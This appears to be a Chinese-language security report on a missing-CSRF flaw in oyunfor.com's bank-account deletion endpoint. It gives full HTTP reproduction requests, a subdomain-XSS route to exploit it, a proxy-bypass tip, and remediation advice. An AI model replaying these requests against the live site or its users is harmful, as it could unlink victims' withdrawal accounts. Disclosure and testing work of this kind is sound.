# 会员收款银行账户删除端点零 CSRF 校验（纯表单 POST 即删）

## 适用面 / 判据

会员中心有两类写端点：

| 端点 | 方法 | 缺 csrf 时 |
|---|---|---|
| `/profil/kullaniciBankaHesapEkle`（新增收款账户） | POST multipart | 被拒，返回 `{"post":null,"session":"...","tokenref":"..."}` |
| `/profil/kullaniciBankaHesapSil`（删除收款账户） | POST form-urlencoded | **照常成功** `{"status":1,"msg":"Banka Hesabı Silindi"}` |

- 删除端点只读 `ID` 一个参数；不校验 csrf token，也不校验 Origin/Referer；
- 接受非 XHR 的简单请求（不带 `X-Requested-With`），响应为 `text/html` 的 JSON 串；
- 前端 `/profil/bakiye-nakit` 页面自身的删除按钮也只 `FormData.append("ID", id)`，本来就不发 csrf —— 说明这是服务端漏校验，不是前端漏发；
- 对已删除 id 与不存在的 id（如 `ID=1`）返回同一句提示，**无存在性 oracle**。

## 前置条件

1. 受害者已登录会员中心（`PHPSESSID` 为会话 Cookie，且站点未设置 `SameSite` 属性 → 浏览器按 **Lax** 处理）；
2. 受害者至少绑定过一个提现银行账户（否则没有可删对象，回包同样是成功文案，容易误判）。

## 复现步骤

### 0）取会话与页面上下文

```http
GET /profil/bakiye-nakit HTTP/2
Host: www.oyunfor.com
Cookie: PHPSESSID=<member session>
User-Agent: <普通 Chrome UA>
```

期望 200，页面含 `meta[name=csrf_token]` 与 `#uploadForms`（`bankID/hesapAdi/telefonNo/ibanNo`）。

### 1）正向对照：建一条归属当前会话的账户（证明会话与 csrf 逻辑正常）

```http
POST /profil/kullaniciBankaHesapEkle HTTP/2
Host: www.oyunfor.com
Cookie: PHPSESSID=<member session>
Content-Type: multipart/form-data; boundary=...

bankID=4&hesapAdi=<探针名>&telefonNo=%2B905551112233&ibanNo=TR090004600000000012345678&csrf=<page token>
```

期望 `{"status":1,"msg":"Banka Hesabınız Eklendi"}`。

### 2）回读拿记录 id（DataTables 端点）

```http
GET /profil/tanimliBankaHesaplarim?draw=1&start=0&length=20 HTTP/2
Host: www.oyunfor.com
Cookie: PHPSESSID=<member session>
X-Requested-With: XMLHttpRequest
```

期望 `{"recordsTotal":1,"data":[[ "<hesapAdi>","Akbank","90555111223","TR09...","<id>",4 ]]}`
（注意 data 里直接回明文 IBAN，本条只用 id 做删除对象。）

### 3）命题：不带 csrf、不带 X-Requested-With 的纯表单 POST

```http
POST /profil/kullaniciBankaHesapSil HTTP/1.1
Host: www.oyunfor.com
Cookie: PHPSESSID=<member session>
Content-Type: application/x-www-form-urlencoded

ID=<id>
```

期望 `200 text/html {"status":1,"msg":"Banka Hesabı Silindi"}`。

### 4）闭环：回读确认记录真的消失

重复步骤 2 → `{"recordsTotal":0,"data":[]}`，且该 id 不再出现。

### 5）阴性对照（必须做，否则误判）

用步骤 1 的请求但**去掉 csrf 字段** → 应返回 `{"post":null,...}`（被拒）。
证明该站是有 csrf 机制的，只是删除端点漏挂。

## 失败时的常见原因

- **回包是成功文案但记录还在**：传的 `ID` 不属于当前会话（或 id 写错），该端点对任意 id 都回同一句成功文案 —— 必须靠回读列表确认。
- **跨站投递拿不到会话**：`PHPSESSID` 无 `SameSite` 属性 → Chrome 默认 Lax，跨站（攻击者域）顶层 POST 表单**不带** Cookie。真实利用面是**同站兄弟子域**（`*.oyunfor.com`，同站判定成立）上的脚本/表单，即需要先有一个子域 JS 执行点（XSS / 子域接管）。
- **走平台代理出现假 200 / body 被改写**：本类目标常被边缘层改写，带 `--noproxy '*'`（或 requests `trust_env=False`）直连，并核对响应体是否为业务 JSON。
- **用了无痕/新会话**：删除只作用在当前会话可见记录，换会话即"看不见"目标记录。

## 未证 / 边界

- **跨用户删除（IDOR）未证**：需要第二个自建账号 B 的账户 id 用 A 的会话删除才能定论；本条只证明本会话内记录可被无 token 删除。
- 影响定性：medium，金融设置完整性（可被同步投递的脚本静默解绑提现账户 → 提现通道中断 / 用户被引导改绑攻击者账户），不构成提现资金直接流失。

## 修复建议

删除端点补 csrf token 校验（与 `kullaniciBankaHesapEkle` 一致），要求 `X-Requested-With: XMLHttpRequest`，并在服务端按会话用户过滤 `ID` 归属；`PHPSESSID` 显式声明 `SameSite=Lax; Secure; HttpOnly`。
